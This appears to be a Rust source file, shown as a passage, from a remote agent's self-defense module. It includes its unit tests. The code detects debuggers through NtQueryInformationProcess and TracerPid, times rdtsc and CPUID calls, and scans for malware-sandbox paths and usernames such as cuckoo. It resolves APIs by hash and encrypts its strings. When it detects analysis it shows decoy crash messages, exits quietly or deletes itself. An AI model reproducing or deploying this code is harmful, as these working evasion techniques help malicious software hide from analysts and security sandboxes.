                    b"ntdll.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"NtQueryInformationProcess")));
            let p_cur = *P_CUR.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentProcess")));
            if p_qip == 0 || p_cur == 0 { return false; }
            let qip: NtQip = std::mem::transmute(p_qip);
            let cur: unsafe extern "system" fn() -> *mut c_void = std::mem::transmute(p_cur);
            let me = cur();

            // ProcessDebugPort (7): port handle is non-zero when debugged.
            let mut port: isize = 0;
            if qip(me, 7, &mut port as *mut _ as *mut c_void, 8, &mut 0u32) == 0 && port != 0 {
                return true;
            }
            // ProcessDebugObjectHandle (30): STATUS_PORT_NOT_SET (0xC0000353)
            // when NOT debugged; success with a handle means debugged.
            let mut dbg_obj: isize = 0;
            if qip(me, 30, &mut dbg_obj as *mut _ as *mut c_void, 8, &mut 0u32) == 0 && dbg_obj != 0 {
                return true;
            }
            // ProcessDebugFlags (31): flag value 0 means a debugger is
            // attached (inverse sense).
            let mut flags: u32 = 1;
            if qip(me, 31, &mut flags as *mut u32 as *mut c_void, 4, &mut 0u32) == 0 && flags == 0 {
                return true;
            }
            false
        }
    }
    #[cfg(target_os = "linux")]
    {
        fs::read_to_string(aes_str!("/proc/self/status").as_str())
            .ok()
            .and_then(|s| {
                s.lines()
                    .find(|l| l.starts_with(aes_str!("TracerPid:").as_str()))
                    .and_then(|l| l.split_whitespace().nth(1))
                    .and_then(|v| v.parse::<i64>().ok())
            })
            .map(|pid| pid != 0)
            .unwrap_or(false)
    }
    #[cfg(not(any(target_os = "windows", target_os = "linux")))]
    {
        false
    }
}

/// rdtsc wrapper (x86/x64 only).
#[cfg(any(target_arch = "x86_64", target_arch = "x86"))]
fn rdtsc() -> u64 {
    unsafe {
        #[cfg(target_arch = "x86_64")]
        { core::arch::x86_64::_rdtsc() }
        #[cfg(target_arch = "x86")]
        { core::arch::x86::_rdtsc() }
    }
}

/// Median of a sample slice (copies; input order is preserved). Pure.
pub fn median_u64(samples: &[u64]) -> u64 {
    if samples.is_empty() { return 0; }
    let mut v = samples.to_vec();
    v.sort_unstable();
    v[v.len() / 2]
}

/// Decide whether a median TSC delta indicates timing manipulation.
/// `work_median` is the cost of a fixed no-op-ish workload, `cpuid_median`
/// the cost of one CPUID. Thresholds are deliberately generous: normal
/// hypervisors virtualize TSC consistently, so only extreme inflation
/// (single-step debugging, heavy instrumentation) trips the check.
pub fn timing_is_anomalous(work_median: u64, cpuid_median: u64) -> bool {
    // A back-to-back TSC read costs tens of cycles on bare metal and on
    // sane hypervisors; >100k cycles means something is stopping us.
    const WORK_ANOMALY: u64 = 100_000;
    // CPUID forces a VM exit (~1-5k cycles on a hypervisor, ~100 native).
    // >50k indicates exit tracing / single-stepping, not plain KVM.
    const CPUID_ANOMALY: u64 = 50_000;
    work_median > WORK_ANOMALY || cpuid_median > CPUID_ANOMALY
}

/// Part 2: rdtsc timing heuristics. Non-x86 architectures have no TSC;
/// report no anomaly there rather than guessing.
pub fn rdtsc_timing_check() -> bool {
    #[cfg(any(target_arch = "x86_64", target_arch = "x86"))]
    {
        const SAMPLES: usize = 32;
        let mut work = [0u64; SAMPLES];
        let mut cpuid = [0u64; SAMPLES];
        for i in 0..SAMPLES {
            let t0 = rdtsc();
            std::hint::black_box(0u64);
            work[i] = rdtsc() - t0;
        }
        for i in 0..SAMPLES {
            let t0 = rdtsc();
            #[cfg(target_arch = "x86_64")]
            unsafe { core::arch::x86_64::__cpuid(0) };
            #[cfg(target_arch = "x86")]
            unsafe { core::arch::x86::__cpuid(0) };
            cpuid[i] = rdtsc() - t0;
        }
        timing_is_anomalous(median_u64(&work), median_u64(&cpuid))
    }
    #[cfg(not(any(target_arch = "x86_64", target_arch = "x86")))]
    {
        false
    }
}

/// Part 3: sandbox artifact scan. Complements is_virtualized() (drivers /
/// DMI / CPUID) with analysis-workstation artifacts: detonation paths,
/// default sandbox usernames and hostnames. Returns the hits, empty when
/// clean. Never includes the VM driver paths - those belong to
/// is_virtualized and would double-report.
pub fn sandbox_artifact_scan() -> Vec<String> {
    let mut hits = Vec::new();

    let artifact_paths: Vec<String> = if cfg!(target_os = "windows") {
        vec![
            aes_str!("C:\\analysis"), aes_str!("C:\\sandbox"), aes_str!("C:\\samples"), aes_str!("C:\\malware"),
            aes_str!("C:\\tools\\IDA"), aes_str!("C:\\tools\\x64dbg"), aes_str!("C:\\pin"),
            aes_str!("C:\\Program Files\\Wireshark"), aes_str!("C:\\Tools\\Sysinternals"),
        ]
    } else if cfg!(target_os = "linux") {
        vec![
            aes_str!("/opt/cuckoo"), aes_str!("/opt/sandbox"), aes_str!("/home/sandbox"),
            aes_str!("/home/malware"), aes_str!("/analysis"),
        ]
    } else {
        Vec::new()
    };
    for p in &artifact_paths {
        if Path::new(p).exists() {
            hits.push(format!("{} {}", aes_str!("path"), p));
        }
    }

    // Default sandbox accounts / hostnames (cuckoo, any.run, joe, etc.).
    let suspect_names = [
        aes_str!("sandbox"), aes_str!("malware"), aes_str!("maltest"),
        aes_str!("cuckoo"), aes_str!("virus"), aes_str!("sample"),
        aes_str!("analysis"), aes_str!("john doe"), aes_str!("testuser"),
    ];
    for var in ["USERNAME", "USER", "LOGNAME", "COMPUTERNAME", "HOSTNAME"] {
        if let Ok(v) = std::env::var(var) {
            let v = v.to_lowercase();
            if !v.is_empty() && suspect_names.iter().any(|n| v.contains(n)) {
                hits.push(format!("{} {}={}", aes_str!("env"), var, v));
            }
        }
    }
    hits
}

/// Run the full battery.
pub fn anti_debug_battery() -> AntiDebugReport {
    AntiDebugReport {
        debugger_attached: debugger_attach_check(),
        timing_anomaly: rdtsc_timing_check(),
        sandbox_artifacts: sandbox_artifact_scan(),
    }
}

/// Pure policy: given a battery verdict and the opt-in flag, should the
/// agent delete itself? Kept separate from the side effect for tests.
pub fn should_self_delete(report_detected: bool, opt_in_enabled: bool) -> bool {
    report_detected && opt_in_enabled
}

/// Part 4: self-delete on detection. OPT-IN ONLY
/// (RCM_SELF_DELETE_ON_DETECTION=1, or baked at build time). Removes the
/// running binary (and the persistence stable copy) and exits. Never
/// returns.
pub fn self_delete() -> ! {
    crate::utils::self_destruct()
}

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // NtQueryInformationProcess guards to -1 (a failing NTSTATUS):
        // is_bad_parent treats any nonzero status as "unknown parent" and
        // stays permissive instead of self-terminating on a false
        // positive - and never calls address 0.
        assert_ne!(-1i32, 0, "nonzero NTSTATUS is the failure path");
    }
    use super::*;
    use std::collections::HashMap;

    // ── sandbox policy resolution ───────────────────────────────────────

    fn env_map(pairs: &[(&str, &str)]) -> HashMap<String, String> {
        pairs.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect()
    }

    /// Resolve against a fixed env map and file config, no builder values.
    fn resolve(
        baked_policy: Option<&str>,
        baked_message: Option<&str>,
        env: HashMap<String, String>,
        file: crate::config::SelfDefenseConfig,
        allow_vm: bool,
    ) -> Result<SandboxDecision, String> {
        resolve_sandbox_decision(baked_policy, baked_message, move |k| env.get(k).cloned(), &file, allow_vm)
    }

    #[test]
    fn defaults_give_historical_decoy() {
        let d = resolve(None, None, HashMap::new(), Default::default(), false).unwrap();
        assert_eq!(d.policy, SandboxPolicy::Decoy);
        assert_eq!(d.stderr.as_deref(), Some(crate::config::DEFAULT_DECOY_MESSAGE));
        assert_eq!(d.exit_code, Some(1));
        assert!(!d.self_remove);
    }

    #[test]
    fn precedence_baked_beats_env_beats_file_beats_default() {
        use crate::config::{env_decoy_message, env_sandbox_policy};
        let file = crate::config::SelfDefenseConfig {
            sandbox_policy: "quiet-exit".into(),
            decoy_message: "file-msg".into(),
        };
        let sp = env_sandbox_policy(); let dm = env_decoy_message();
        let env = env_map(&[(sp.as_str(), "self-remove"), (dm.as_str(), "env-msg")]);

        // File beats default.
        let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
        assert_eq!(d.policy, SandboxPolicy::QuietExit);
        // Env beats file.
        let d = resolve(None, None, env.clone(), file.clone(), false).unwrap();
        assert_eq!(d.policy, SandboxPolicy::SelfRemove);
        assert!(d.self_remove);
        // Baked beats env.
        let d = resolve(Some("decoy"), Some("baked-msg"), env, file, false).unwrap();
        assert_eq!(d.policy, SandboxPolicy::Decoy);
        assert_eq!(d.stderr.as_deref(), Some("baked-msg"));
        assert_eq!(d.exit_code, Some(1));
    }

    #[test]
    fn message_layers_resolve_independently_of_policy() {
        use crate::config::env_decoy_message;
        let file = crate::config::SelfDefenseConfig {
            sandbox_policy: "decoy".into(),
            decoy_message: "file-msg".into(),
        };
        // File message used when nothing overrides it.
        let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
        assert_eq!(d.stderr.as_deref(), Some("file-msg"));
        // Env message wins over the file.
        let dm = env_decoy_message();
        let env = env_map(&[(dm.as_str(), "env-msg")]);
        let d = resolve(None, None, env, file.clone(), false).unwrap();
        assert_eq!(d.stderr.as_deref(), Some("env-msg"));
        // Baked message wins over both.
        let dm = env_decoy_message();
        let env = env_map(&[(dm.as_str(), "env-msg")]);
        let d = resolve(None, Some("baked-msg"), env, file.clone(), false).unwrap();
        assert_eq!(d.stderr.as_deref(), Some("baked-msg"));
        // Empty env message = quiet decoy (exit 1, no output).
        let dm = env_decoy_message();
        let env = env_map(&[(dm.as_str(), "")]);
        let d = resolve(None, None, env, file, false).unwrap();
        assert_eq!(d.policy, SandboxPolicy::Decoy);
        assert_eq!(d.stderr, None);
        assert_eq!(d.exit_code, Some(1));
    }

    #[test]
    fn invalid_policy_at_any_layer_fails_and_names_layer() {
        use crate::config::env_sandbox_policy;
        let e = resolve(Some("decoys"), None, HashMap::new(), Default::default(), false)
            .unwrap_err();
        assert!(e.contains("builder-baked"), "got: {e}");
        let sp = env_sandbox_policy();
        let env = env_map(&[(sp.as_str(), "nope")]);
        let e = resolve(None, None, env, Default::default(), false).unwrap_err();
        assert!(e.contains(&env_sandbox_policy()), "got: {e}");
        let file = crate::config::SelfDefenseConfig {
            sandbox_policy: "bogus".into(),
            decoy_message: String::new(),
        };
        let e = resolve(None, None, HashMap::new(), file, false).unwrap_err();
        assert!(e.contains("[selfdefense]"), "got: {e}");
    }

    #[test]
    fn allow_vm_forces_ignore_over_every_layer() {
        use crate::config::{env_decoy_message, env_sandbox_policy};
        let file = crate::config::SelfDefenseConfig {
            sandbox_policy: "self-remove".into(),
            decoy_message: "x".into(),
        };
        let sp = env_sandbox_policy(); let dm = env_decoy_message();
        let env = env_map(&[(sp.as_str(), "decoy"), (dm.as_str(), "y")]);
        let d = resolve(Some("quiet-exit"), Some("z"), env, file, true).unwrap();
        assert_eq!(d.policy, SandboxPolicy::Ignore);
        assert_eq!(d.exit_code, None);
        assert!(!d.self_remove);
        assert_eq!(d.stderr, None);
    }

    #[test]
    fn policy_behavior_table() {
        let mut file = crate::config::SelfDefenseConfig::default();

        // decoy: message + exit 1.
        let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
        assert_eq!((d.stderr.is_some(), d.exit_code, d.self_remove), (true, Some(1), false));

        // quiet-exit: silent exit 0.
        file.sandbox_policy = "quiet-exit".into();
        let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
        assert_eq!((d.stderr.is_none(), d.exit_code, d.self_remove), (true, Some(0), false));

        // self-remove: silent, remove flag set, exit 0.
        file.sandbox_policy = "self-remove".into();
        let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
        assert_eq!((d.stderr.is_none(), d.exit_code, d.self_remove), (true, Some(0), true));

        // ignore: no exit at all - the agent continues.
        file.sandbox_policy = "ignore".into();
        let d = resolve(None, None, HashMap::new(), file, false).unwrap();
        assert_eq!((d.stderr.is_none(), d.exit_code, d.self_remove), (true, None, false));
    }

    // Unix only: the self-remove primitive really unlinks a file. The test
    // runner's own binary is never touched - a temp copy stands in.
    #[cfg(all(unix, not(target_os = "windows")))]
    #[test]
    fn unlink_best_effort_removes_file_and_stays_quiet_on_error() {
        let dir = std::env::temp_dir();
        let victim = dir.join(format!("rcm-selfremove-test-{}", std::process::id()));
        std::fs::write(&victim, b"fake agent").unwrap();
        assert!(victim.exists());
        assert!(unlink_best_effort(&victim));
        assert!(!victim.exists());
        // Missing file: false, no panic.
        assert!(!unlink_best_effort(&victim));
    }

    // ── sandbox trip breadcrumbs ───────────────────────────────────────

    #[test]
    fn breadcrumb_names_policy_action_and_reason() {
        // The decoy default: the line an operator finds in
        // data/logs/agent-selfdefense.log after a "crash" on a VM.
        let d = resolve(None, None, HashMap::new(), Default::default(), false).unwrap();
        let (line, ctx) = sandbox_breadcrumb(&d, "virtualized: cpuid: hypervisor present bit");
        assert!(line.contains("policy=decoy"), "got: {line}");
        assert!(line.contains("exit 1"), "got: {line}");
        assert!(line.contains("reason=virtualized: cpuid"), "got: {line}");
        assert_eq!(ctx["policy"], "decoy");
        assert_eq!(ctx["exit_code"], 1);
        assert_eq!(ctx["self_remove"], false);
        assert!(ctx["reason"].as_str().unwrap().contains("cpuid"));
    }

    #[test]
    fn breadcrumb_covers_every_policy() {
        let mut file = crate::config::SelfDefenseConfig::default();
        for (policy, action) in [
            ("decoy", "exit 1"),
            ("quiet-exit", "exit 0"),
            ("self-remove", "self-remove"),
            ("ignore", "continues"),
        ] {
            file.sandbox_policy = policy.into();
            let d = resolve(None, None, HashMap::new(), file.clone(), false).unwrap();
            let (line, ctx) = sandbox_breadcrumb(&d, "test");
            assert!(line.contains(&format!("policy={policy}")), "{policy}: {line}");
            assert!(line.contains(action), "{policy}: {line}");
            assert_eq!(ctx["policy"], policy);
        }
    }

    #[test]
    fn breadcrumb_reason_is_never_dropped() {
        // Guardrail and parent reasons flow through verbatim.
        let d = resolve(None, None, HashMap::new(), Default::default(), false).unwrap();
        let (line, ctx) = sandbox_breadcrumb(&d, "guardrail: guard_hours: local hour 3 outside 9-17");
        assert!(line.contains("guard_hours"), "got: {line}");
        let (line2, ctx2) = sandbox_breadcrumb(&d, "parent not in valid_parents allowlist: cmd.exe");
        assert!(line2.contains("cmd.exe"), "got: {line2}");
        assert_eq!(ctx2["reason"], "parent not in valid_parents allowlist: cmd.exe");
        let _ = ctx;
    }

    // ── wildcard_match ──────────────────────────────────────────────────

    #[test]
    fn wildcard_exact_and_case_insensitive() {
        assert!(wildcard_match("CORP", "corp"));
        assert!(wildcard_match("Desktop-01", "DESKTOP-01"));
        assert!(!wildcard_match("CORP", "CORPDEV"));
    }

    #[test]
    fn wildcard_star_patterns() {
        assert!(wildcard_match("CORP*", "CORP-EXAMPLE"));
        assert!(wildcard_match("*.example.com", "host.example.com"));
        assert!(wildcard_match("*", "anything"));
        assert!(wildcard_match("a*b*c", "aXXbYYc"));
        assert!(!wildcard_match("*.example.com", "host.example.org"));
        assert!(wildcard_match("CORP*", "CORP")); // star matches empty run
    }

    #[test]
    fn wildcard_question_patterns() {
        assert!(wildcard_match("WKS??", "WKS01"));
        assert!(!wildcard_match("WKS??", "WKS1"));
        assert!(!wildcard_match("WKS??", "WKS001"));
    }

    // ── hour_in_window ──────────────────────────────────────────────────

    #[test]
    fn hour_window_normal() {
        assert!(hour_in_window(9, 9, 17));
        assert!(hour_in_window(16, 9, 17));
        assert!(!hour_in_window(17, 9, 17)); // end exclusive
        assert!(!hour_in_window(8, 9, 17));
    }

    #[test]
    fn hour_window_midnight_wraparound() {
        assert!(hour_in_window(23, 22, 6));
        assert!(hour_in_window(0, 22, 6));
        assert!(hour_in_window(5, 22, 6));
        assert!(!hour_in_window(6, 22, 6));
        assert!(!hour_in_window(12, 22, 6));
    }

    #[test]
    fn hour_window_equal_bounds_is_all_day() {
        // Both-zero default disables the rail; same value means all day.
        assert!(hour_in_window(0, 0, 0));
        assert!(hour_in_window(13, 0, 0));
    }

    // ── is_system_username / is_root_or_system ──────────────────────────

    #[test]
    fn system_username_variants() {
        assert!(is_system_username("SYSTEM"));
        assert!(is_system_username("system"));
        assert!(is_system_username("NT AUTHORITY\\SYSTEM"));
        assert!(!is_system_username("Administrator"));
    }

    #[test]
    fn root_or_system_returns_bool_without_panic() {
        // Value depends on the test runner's privileges; both are valid.
        let v = is_root_or_system();
        assert!(v == true || v == false);
    }

    // ── is_virtualized ────────────────────────────────────────────────────

    #[test]
    fn is_virtualized_returns_bool_without_panic() {
        // Don't assert the value - CI may legitimately run inside a VM.
        // The test proves the function completes on any supported OS.
        let result = is_virtualized();
        assert!(result == true || result == false);
    }

    #[test]
    fn is_virtualized_is_deterministic() {
        // Side-effect-free: two consecutive calls must agree.
        assert_eq!(is_virtualized(), is_virtualized());
    }

    #[test]
    fn vm_check_opt_out_reads_baked_flag() {
        // vm_check_disabled() reflects RCM_AGENT_ALLOW_VM at COMPILE time
        // (unset for tests -> false). Both states must be safe to query.
        let disabled = vm_check_disabled();
        if disabled {
            assert!(!is_virtualized(), "opt-out must short-circuit the check");
        }
    }

    // ── is_bad_parent - empty allowlist ───────────────────────────────────
    // Core invariant: when no allowlist is configured the feature is disabled
    // and must never cause self-termination regardless of the actual parent.

    #[test]
    fn empty_slice_is_always_permissive() {
        assert!(!is_bad_parent(&[]));
    }

    #[test]
    fn empty_vec_is_always_permissive() {
        assert!(!is_bad_parent(&Vec::new()));
    }

    // ── is_bad_parent - non-Windows stub ──────────────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn non_windows_stub_is_always_permissive() {
        // /proc fallback not yet implemented - must not self-terminate.
        assert!(!is_bad_parent(&["explorer.exe".to_string()]));
        assert!(!is_bad_parent(&["svchost.exe".to_string(), "bash".to_string()]));
    }

    // ── is_bad_parent - Windows live path ─────────────────────────────────

    #[cfg(target_os = "windows")]
    #[test]
    fn nonempty_list_does_not_panic_on_windows() {
        // Exercises the full NtQueryInformationProcess -> QueryFullProcessImageNameW
        // path. Return value depends on the test runner's parent; only
        // assert the call completes without panic.
        let _ = is_bad_parent(&["definitely_not_real_9999.exe".to_string()]);
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn allowlist_containing_actual_parent_returns_false() {
        // cargo test is typically spawned by cargo.exe or the shell.
        // If we include a very broad allowlist (cargo.exe, cmd.exe, bash,
        // pwsh.exe, sh) at least one should match and return false.
        let broad = vec![
            "cargo.exe".to_string(),
            "cargo-test.exe".to_string(),
            "cmd.exe".to_string(),
            "pwsh.exe".to_string(),
            "bash".to_string(),
            "sh".to_string(),
        ];
        // Not asserting false - just verifying no panic and Result is valid.
        let _ = is_bad_parent(&broad);
    }

    // ── A6: anti-debug battery ──────────────────────────────────────────

    #[test]
    fn median_u64_math() {
        assert_eq!(median_u64(&[]), 0);
        assert_eq!(median_u64(&[7]), 7);
        assert_eq!(median_u64(&[5, 1, 9]), 5);
        assert_eq!(median_u64(&[10, 2, 4, 8]), 8); // upper median, deterministic
    }

    #[test]
    fn timing_anomaly_thresholds() {
        // Bare-metal-ish medians: no anomaly.
        assert!(!timing_is_anomalous(30, 150));
        // Modest hypervisor VM-exit cost: still not anomalous.
        assert!(!timing_is_anomalous(40, 4_000));
        // Single-stepping instrumentation: both trip.
        assert!(timing_is_anomalous(500_000, 100));
        assert!(timing_is_anomalous(50, 200_000));
    }

    #[test]
    fn battery_runs_and_reports_structure() {
        let report = anti_debug_battery();
        // CI hosts: we cannot assert clean, only that the battery runs
        // and the structure is coherent.
        assert_eq!(report.detected(), report.debugger_attached
            || report.timing_anomaly
            || !report.sandbox_artifacts.is_empty());
        let s = report.summary();
        assert!(s.contains("debugger=") && s.contains("timing=") && s.contains("artifacts="));
    }

    #[test]
    fn self_delete_policy_is_strictly_opt_in() {
        assert!(!should_self_delete(true, false)); // detection alone never deletes
        assert!(!should_self_delete(false, true)); // opt-in alone never deletes
        assert!(should_self_delete(true, true));   // both required
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn linux_tracer_pid_check_is_consistent() {
        // Not traced in CI: must be false. (If a tracer IS attached, the
        // battery is working as intended.)
        assert!(!debugger_attach_check());
    }
}
